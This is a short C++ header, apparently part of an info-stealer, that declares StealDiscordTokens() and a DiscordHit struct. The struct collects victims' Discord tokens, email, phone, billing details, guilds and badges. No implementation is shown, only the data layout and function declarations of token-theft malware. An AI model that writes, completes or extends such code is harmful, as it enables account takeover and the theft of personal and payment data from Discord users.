#pragma once
#include <string>
#include <vector>

struct DiscordHit {
    std::string client;
    std::string username;
    std::string id;
    std::string email;
    std::string phone;
    std::string nitro;
    std::string badges;
    std::string billing;
    std::string guilds;
    std::string avatar;
    std::string token;
};

std::string DiscordAvatarUrl(const DiscordHit& h);
std::vector<DiscordHit> StealDiscordTokens();
